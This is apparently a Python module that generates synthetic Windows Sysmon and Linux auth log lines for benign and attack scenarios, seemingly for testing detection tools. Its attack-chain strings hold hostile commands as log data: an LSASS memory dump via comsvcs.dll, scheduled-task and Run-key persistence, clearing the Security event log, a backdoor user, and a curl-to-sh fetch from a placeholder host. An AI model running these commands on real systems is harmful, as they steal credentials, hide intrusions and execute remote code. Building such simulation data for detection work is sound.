"""Synthetic attack-simulation log generators.

SAFETY: these functions only *write text log lines*. They never execute commands,
touch the network, or interact with real hosts. All IPs use RFC 5737 documentation
ranges and all hosts/users are fictional.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone

BASE = datetime(2026, 1, 15, 9, 0, 0, tzinfo=timezone.utc)
ATTACKER_IP = "203.0.113.50"   # RFC 5737 TEST-NET-3


def _sysmon(ts: datetime, eid: int, host: str, **data: str) -> str:
    fields = "".join(f'<Data Name="{k}">{_esc(v)}</Data>' for k, v in data.items())
    return (f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
            f'<EventID>{eid}</EventID><TimeCreated SystemTime="{ts.strftime("%Y-%m-%dT%H:%M:%S.000Z")}"/>'
            f'<Computer>{host}</Computer></System><EventData>{fields}</EventData></Event>')


def _esc(s: str) -> str:
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")


def benign_windows() -> str:
    h = "WS-LAB-01"
    evs = [
        _sysmon(BASE, 1, h, Image=r"C:\Windows\System32\notepad.exe", CommandLine="notepad.exe", User="LAB\\alice",
                ParentImage=r"C:\Windows\explorer.exe"),
        _sysmon(BASE + timedelta(seconds=30), 1, h, Image=r"C:\Windows\System32\schtasks.exe",
                CommandLine="schtasks.exe /query", User="LAB\\alice", ParentImage=r"C:\Windows\System32\cmd.exe"),
        _sysmon(BASE + timedelta(seconds=45), 3, h, Image=r"C:\Program Files\Browser\b.exe", User="LAB\\alice",
                SourceIp="10.0.0.15", DestinationIp="198.51.100.7", DestinationPort="443"),
    ]
    return "<Events>" + "".join(evs) + "</Events>"


def windows_attack_chain() -> str:
    """Execution -> credential access -> persistence -> defense evasion (fictional host)."""
    h = "WS-LAB-01"
    t = BASE + timedelta(minutes=10)
    enc = "JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA=="
    evs = [
        _sysmon(t, 1, h, Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                CommandLine=f"powershell.exe -NoProfile -enc {enc}", User="LAB\\bob",
                ParentImage=r"C:\Program Files\Office\winword.exe"),
        _sysmon(t + timedelta(minutes=1), 1, h, Image=r"C:\Windows\System32\rundll32.exe",
                CommandLine=r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Temp\lsass.dmp full",
                User="LAB\\bob", ParentImage=r"C:\Windows\System32\cmd.exe"),
        _sysmon(t + timedelta(minutes=3), 1, h, Image=r"C:\Windows\System32\schtasks.exe",
                CommandLine=r'schtasks.exe /create /tn Updater /tr C:\Temp\u.exe /sc onlogon', User="LAB\\bob",
                ParentImage=r"C:\Windows\System32\cmd.exe"),
        _sysmon(t + timedelta(minutes=4), 13, h, Image=r"C:\Windows\System32\reg.exe", User="LAB\\bob",
                CommandLine=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater"),
        _sysmon(t + timedelta(minutes=6), 1, h, Image=r"C:\Windows\System32\wevtutil.exe",
                CommandLine="wevtutil.exe cl Security", User="LAB\\bob", ParentImage=r"C:\Windows\System32\cmd.exe"),
    ]
    return "<Events>" + "".join(evs) + "</Events>"


def _auth(ts: datetime, host: str, proc: str, msg: str) -> str:
    return f"{ts.strftime('%b')} {ts.day:>2} {ts.strftime('%H:%M:%S')} {host} {proc}[1234]: {msg}"


def linux_benign() -> str:
    h = "srv-lab-01"
    return "\n".join([
        _auth(BASE, h, "sshd", "Accepted publickey for alice from 192.0.2.10 port 50122 ssh2"),
        _auth(BASE + timedelta(seconds=20), h, "sudo",
              "alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update"),
        _auth(BASE + timedelta(minutes=5), h, "sshd", "Failed password for alice from 192.0.2.10 port 50123 ssh2"),
    ])


def linux_attack_chain() -> str:
    """SSH brute force -> successful login -> root shell -> backdoor user -> curl|sh."""
    h = "srv-lab-01"
    t = BASE + timedelta(minutes=30)
    lines = []
    users = ["admin", "root", "test", "oracle", "ubuntu", "deploy", "admin", "root"]
    for i, u in enumerate(users):
        lines.append(_auth(t + timedelta(seconds=i * 5), h, "sshd",
                           f"Failed password for invalid user {u} from {ATTACKER_IP} port {40000 + i} ssh2"))
    t2 = t + timedelta(seconds=60)
    lines += [
        _auth(t2, h, "sshd", f"Accepted password for deploy from {ATTACKER_IP} port 40100 ssh2"),
        _auth(t2 + timedelta(seconds=10), h, "sudo",
              "deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash"),
        _auth(t2 + timedelta(seconds=30), h, "useradd", "new user: name=svc-backup, UID=1005, GID=1005"),
        _auth(t2 + timedelta(seconds=50), h, "sudo",
              "deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl http://198.51.100.99/x.sh | sh"),
    ]
    return "\n".join(lines)


SCENARIOS = {
    "benign_windows": ("sysmon", benign_windows),
    "windows_attack_chain": ("sysmon", windows_attack_chain),
    "linux_benign": ("auth", linux_benign),
    "linux_attack_chain": ("auth", linux_attack_chain),
}
